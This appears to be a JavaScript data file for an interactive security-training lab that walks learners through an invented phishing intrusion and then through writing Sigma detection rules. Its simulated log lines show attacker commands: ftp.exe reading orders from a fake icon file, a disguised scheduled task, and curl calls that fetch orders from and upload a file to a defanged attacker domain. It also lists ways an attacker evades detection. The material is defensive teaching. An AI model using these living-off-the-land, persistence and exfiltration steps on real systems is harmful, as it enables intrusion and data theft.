// The computer and the log of the case. Everything here is invented, made from what the reports describe.
// LAB.log: h computer, t time, k kind (proc, dns, file), a attack line; for a process: p program, c command, f its father, o original name
(root=>{
const S='C:\\Windows\\System32\\',N='NADIA-PC',O='OMAR-PC',F='FILES-01',B='C:\\Windows\\explorer.exe',V=S+'svchost.exe',U='C:\\Users\\nadia\\',DN=U+'Downloads\\NV-683\\';
const P=(h,t,p,c,f,a,x)=>({h,t,k:'proc',p,c,f,a,...x}),D=(h,t,q,p,a,x)=>({h,t,k:'dns',q,p,a,...x}),W=(h,t,w,q,p,a,x)=>({h,t,k:'file',w,q,p,a,...x});
const log=[
 P(F,'02:00:00',S+'cmd.exe','cmd.exe /c C:\\Jobs\\nightly.bat',V,0,{y:'The night job of the file server. It has run every night for years.'}),
 P(F,'02:00:02',S+'ftp.exe','ftp.exe -s:C:\\Jobs\\send_report.txt',S+'cmd.exe',0,{y:'The same old program, for its real work: it sends a report to another office.'}),
 P(F,'02:04:10',S+'curl.exe','curl.exe -o C:\\Jobs\\rates.csv https://rates.example/today.csv',S+'cmd.exe',0),
 P(N,'08:51:12','C:\\Program Files\\Mail\\mail.exe','mail.exe',B,0,{y:'She opens her mail at the start of the day.'}),
 P(N,'08:52:40','C:\\Program Files\\Browser\\browser.exe','browser.exe',B,0,{y:'She opens the browser.'}),
 D(N,'08:52:44','news.example','browser.exe',0,{y:'She reads the news. Nothing strange.'}),
 P(N,'09:03:18','C:\\Program Files\\Sheets\\sheets.exe','sheets.exe "'+U+'Documents\\Budget 2027.xlsx"',B,0,{y:'She works on the budget.'}),
 P(O,'09:40:07',S+'msiexec.exe','msiexec.exe /i "C:\\Installers\\PdfReader.msi" /passive',S+'cmd.exe',0),
 P(O,'10:03:15',S+'cmd.exe','cmd.exe /c start "" guests.xlsx & msiexec.exe /i Visa_Details.msi /qn',B,1),
 P(O,'10:03:16',S+'msiexec.exe','msiexec.exe /i Visa_Details.msi /qn',S+'cmd.exe',1),
 P(O,'10:03:24','C:\\Users\\omar\\AppData\\Local\\bruzsvc.exe','bruzsvc.exe',S+'msiexec.exe',1),
 D(O,'10:03:31','rivingtonclarks[.]com','bruzsvc.exe',1),
 P(N,'10:15:00',S+'usoclient.exe','usoclient.exe StartScan',V,0,{y:'This one is the real Windows Update. Its father is svchost, and it is where it should be.'}),
 D(N,'11:20:09','printer.office.example','spoolsv.exe',0,{y:'The printer.'}),
 P(O,'11:45:30',S+'cmd.exe','cmd.exe',B,0),
 W(N,'14:11:32','new',U+'Downloads\\NV-683 Request for Bilateral Meeting.zip','mail.exe',1,{y:'She saved the attachment of the message.'}),
 W(N,'14:12:05','new',DN+'res.ico','explorer.exe',1,{y:'The false icon came out of the zip.'}),
 P(N,'14:12:41',S+'ftp.exe','ftp.exe -s:res.ico',B,1,{o:'ftp.exe',y:'ftp.exe started, and read its orders from the icon.'}),
 P(N,'14:12:41',S+'cmd.exe','cmd.exe /c more res.ico',S+'ftp.exe',1,{y:'ftp.exe opened a command line, to run those orders.'}),
 P(N,'14:12:43',S+'schtasks.exe','schtasks.exe /create /tn "Microsoft Update Check" ...',S+'cmd.exe',1,{y:'It created the task that you have just found.'}),
 P(N,'14:12:44',S+'curl.exe','curl.exe -o err.log https://techtalkhelp[.]com/...',S+'cmd.exe',1,{y:'It asked the attackers for orders, and saved them on this computer. This comes in, it does not go out.'}),
 D(N,'14:12:44','techtalkhelp[.]com','curl.exe',1,{y:'The computer asked where the attackers\u2019 website is. Nothing has been sent yet.'}),
 P(N,'14:12:58',S+'tasklist.exe','tasklist.exe',S+'cmd.exe',1,{y:'It looked at which programs were running here.'}),
 W(N,'14:13:02','new',U+'AppData\\Local\\Temp\\abc.pdf','cmd.exe',1,{y:'It wrote a PDF with the list of her folders. The file is still on this computer.'}),
 P(N,'14:13:09',S+'curl.exe','curl.exe -F file=@abc.pdf https://techtalkhelp[.]com/...',S+'cmd.exe',1,{key:'out',y:'It sent the file abc.pdf to the attackers\u2019 website.'}),
 W(N,'14:13:12','gone',U+'AppData\\Local\\Temp\\abc.pdf','cmd.exe',1,{y:'It deleted the PDF, so that nobody would find it.'}),
 P(N,'14:20:33','C:\\Program Files\\Browser\\browser.exe','browser.exe https://menu.office.example',B,0,{y:'Nadia looked at the menu of the canteen.'}),
 P(N,'14:42:43',S+'cmd.exe','cmd.exe /c curl.exe -o err.log https://techtalkhelp[.]com/...',V,1,{y:'The task woke up, and asked for more orders.'}),
];
// what the attacker can change. Each one rewrites the log
const swap=(l,f)=>l.map(e=>e.a?f({...e}):e),all=(e,a,b)=>{for(const k of['p','c','f','q'])if(e[k])e[k]=e[k].split(a).join(b);return e};
const moves=[
 {id:'end',n:'Another file ending',d:'res.ico is now called res.dat',f:l=>swap(l,e=>all(e,'res.ico','res.dat'))},
 {id:'copy',n:'A copy of ftp.exe',d:'It runs from a copy called help.exe',f:l=>swap(l,e=>{for(const k of['p','f'])if(e[k]===S+'ftp.exe')e[k]='C:\\Users\\Public\\help.exe';if(e.c)e.c=e.c.replace(/^ftp\.exe/,'help.exe');return e})},
 {id:'name',n:'New names',d:'The installer and the spy have other names',f:l=>swap(l,e=>all(all(e,'Visa_Details.msi','Travel_Form.msi'),'bruzsvc.exe','prnhost.exe'))},
 {id:'site',n:'New addresses',d:'They buy other domains',f:l=>swap(l,e=>all(all(e,'techtalkhelp[.]com','new-address.example'),'rivingtonclarks[.]com','other-address.example'))},
];
// the fields that Sigma expects
const event=e=>{const o=x=>x&&x.split('\\').pop(),r=x=>x&&x.split('[.]').join('.');return e.k==='proc'?{cat:'process_creation',src:e,d:{Image:e.p,OriginalFileName:e.o||o(e.p),CommandLine:r(e.c),ParentImage:e.f}}:e.k==='dns'?{cat:'dns_query',src:e,d:{QueryName:r(e.q),Image:e.p}}:{cat:'file_event',src:e,d:{TargetFilename:e.q,Image:e.p}}};
root.LAB={log,moves,event,me:N,
 rules:[
  {f:'sigma/01',n:'The behaviour',cat:'process_creation',for:[N],d:'An old program does something that is not its job.'},
  {f:'sigma/02',n:'The names',cat:'process_creation',for:[O],d:'The names that this group gives to its files.'},
  {f:'sigma/03',n:'The addresses',cat:'dns_query',for:[N,O],d:'The domains that the reports published.'}],
 people:{[N]:'Nadia\u2019s computer',[O]:'Omar\u2019s computer',[F]:'The file server'},
 dare:{moves:['end','copy'],rule:0,answer:`selection:
  OriginalFileName: 'ftp.exe'
  CommandLine|contains: '-s:'
filter_night_job:
  CommandLine|contains: '\\Jobs\\'
condition: selection and not filter_night_job
`},
 from:'14:05',
 ask:[
  {id:'in',app:'mail',q:'Which message brought the attack?',how:'Open the messages. When you know which one it is, press the orange button.',b:'It is this message',ok:'Yes. It comes from outside, it is in a hurry, and it brings a zip.'},
  {id:'orders',app:'files',q:'Which file gave the orders?',how:'This is what was inside the zip. Open the files and look at what they really are.',b:'It is this file',ok:'Yes. It is called icon, but inside there is a list of orders. The old program ftp.exe read it and obeyed.'},
  {id:'back',app:'tasks',q:'Which task wakes the attack up?',how:'The attack comes back every half hour. These are the things that the computer does by itself.',b:'It is this task',ok:'Yes. It has a Microsoft name, but it talks to a website that is not Microsoft\u2019s.'},
  {id:'out',app:'log',q:'Which line shows the theft?',how:'This is what the computer did after she opened the invitation. Open a line to see what it means.',b:'It is this line',ok:'Yes. The list of her folders left this computer 28 seconds after she opened the file.',no:'Not this one. Look for the line in which something goes out.'}],
 mail:[
  {f:'IT help',s:'The new printer is ready',t:'Mon 16:20',b:['The printer on the second floor works again.','You do not have to install anything.'],y:'Not this one. It asks for nothing, it has no link and no file. It is only a notice.'},
  {f:'Canteen',s:'Menu of the week',t:'Mon 17:02',b:['Tuesday: lentils or fish.','Wednesday: rice.'],at:'menu.pdf',y:'Not this one. It has a file, but it is a real PDF, and it arrives every Monday from the same address.'},
  {f:'Protocol Office',ad:'protocol.office@mail.example',s:'NV-683 Request for Bilateral Meeting',t:'Tue 14:05',b:['Dear Madam,','Please find attached the request for a bilateral meeting. We need your answer today.','With our highest consideration,'],at:'NV-683 Request for Bilateral Meeting.zip',key:'in'},
  {f:'Omar',s:'Lunch?',t:'Tue 12:40',b:['I am going down at one. Are you coming?'],y:'Not this one. Omar only wants to have lunch.'},
  {f:'Travel desk',s:'Your ticket for the 24th',t:'Tue 09:15',b:['Your train is booked. The ticket is in the travel application.'],y:'Not this one. She asked for that ticket, and the message does not send her anywhere.'}],
 files:[
  {n:'Request for Bilateral Meeting.pdf',i:'doc',v:'It looks like a document, but it is a shortcut. It opens ftp.exe, and tells it to read its orders in another file:',code:'ftp.exe -s:res.ico',y:'Very close. This one only says where the orders are. Look at the name of the file in the command.'},
  {n:'Programme.txt',i:'doc',v:'10:00 Welcome\n11:00 Meeting\n13:00 Lunch',y:'Not this one. It is only the programme of the visit.'},
  {n:'res.ico',i:'img',v:'It says that it is an icon, but it is not a picture. Inside there is text:',code:'!more res.ico\n! ... create a task\n! ... ask techtalkhelp[.]com for orders\n! ... show a false error',key:'orders'},
  {n:'flag.png',i:'img',v:'A small picture of a flag. It opens as a picture.',y:'Not this one. It is a real picture.'}],
 tasks:[
  {n:'Browser update',w:'Every day at 11:00',r:'C:\\Program Files\\Browser\\update.exe',y:'Not this one. It runs the updater of the browser, from the folder of the browser.'},
  {n:'Disk check',w:'Sundays at 03:00',r:S+'defrag.exe C:',y:'Not this one. It is a Windows task, and it runs a Windows tool for disks.'},
  {n:'Microsoft Update Check',w:'Every 30 minutes',r:'cmd.exe /c curl.exe -o err.log https://techtalkhelp[.]com/...',key:'back'},
  {n:'Sync the clock',w:'Every day at 05:00',r:S+'w32tm.exe /resync',y:'Not this one. It sets the clock. It does not talk to anybody strange.'},
  {n:'Antivirus scan',w:'Every day at 13:00',r:'C:\\Program Files\\Guard\\scan.exe /quick',y:'Not this one. It is the daily scan of the antivirus.'}],
 plain:'It rings if ftp.exe opens a file that ends in .ico, or if ftp.exe starts another program.',
 fix:[
  {n:'Look for .dat as well',d:'We add the new ending to the list.',bad:'It rings today. But tomorrow the attacker calls his file res.txt, and you are blind again. You are always one step behind.',next:['res.dat','res.txt'],rule:`a:
  OriginalFileName: 'ftp.exe'
  CommandLine|contains: ['.ico', '.dat']
condition: a
`},
  {n:'Look for any use of ftp',d:'It does not matter what it does.',bad:'It rings for the attack. But it also rings every night at two, because the file server uses ftp to send a report. In a week, nobody will look at that alarm.',rule:`a:
  OriginalFileName: 'ftp.exe'
condition: a
`},
  {n:'Look for ftp reading a list of orders',d:'With any name, except the night job that we know.',good:'It rings for the attack, and it is quiet at night. You no longer look at the name, but at what it does. A copy can have another name, and Windows still knows the original one.',rule:null}]
};
if(typeof module==='object')module.exports=root.LAB;
})(typeof window==='object'?window:globalThis);
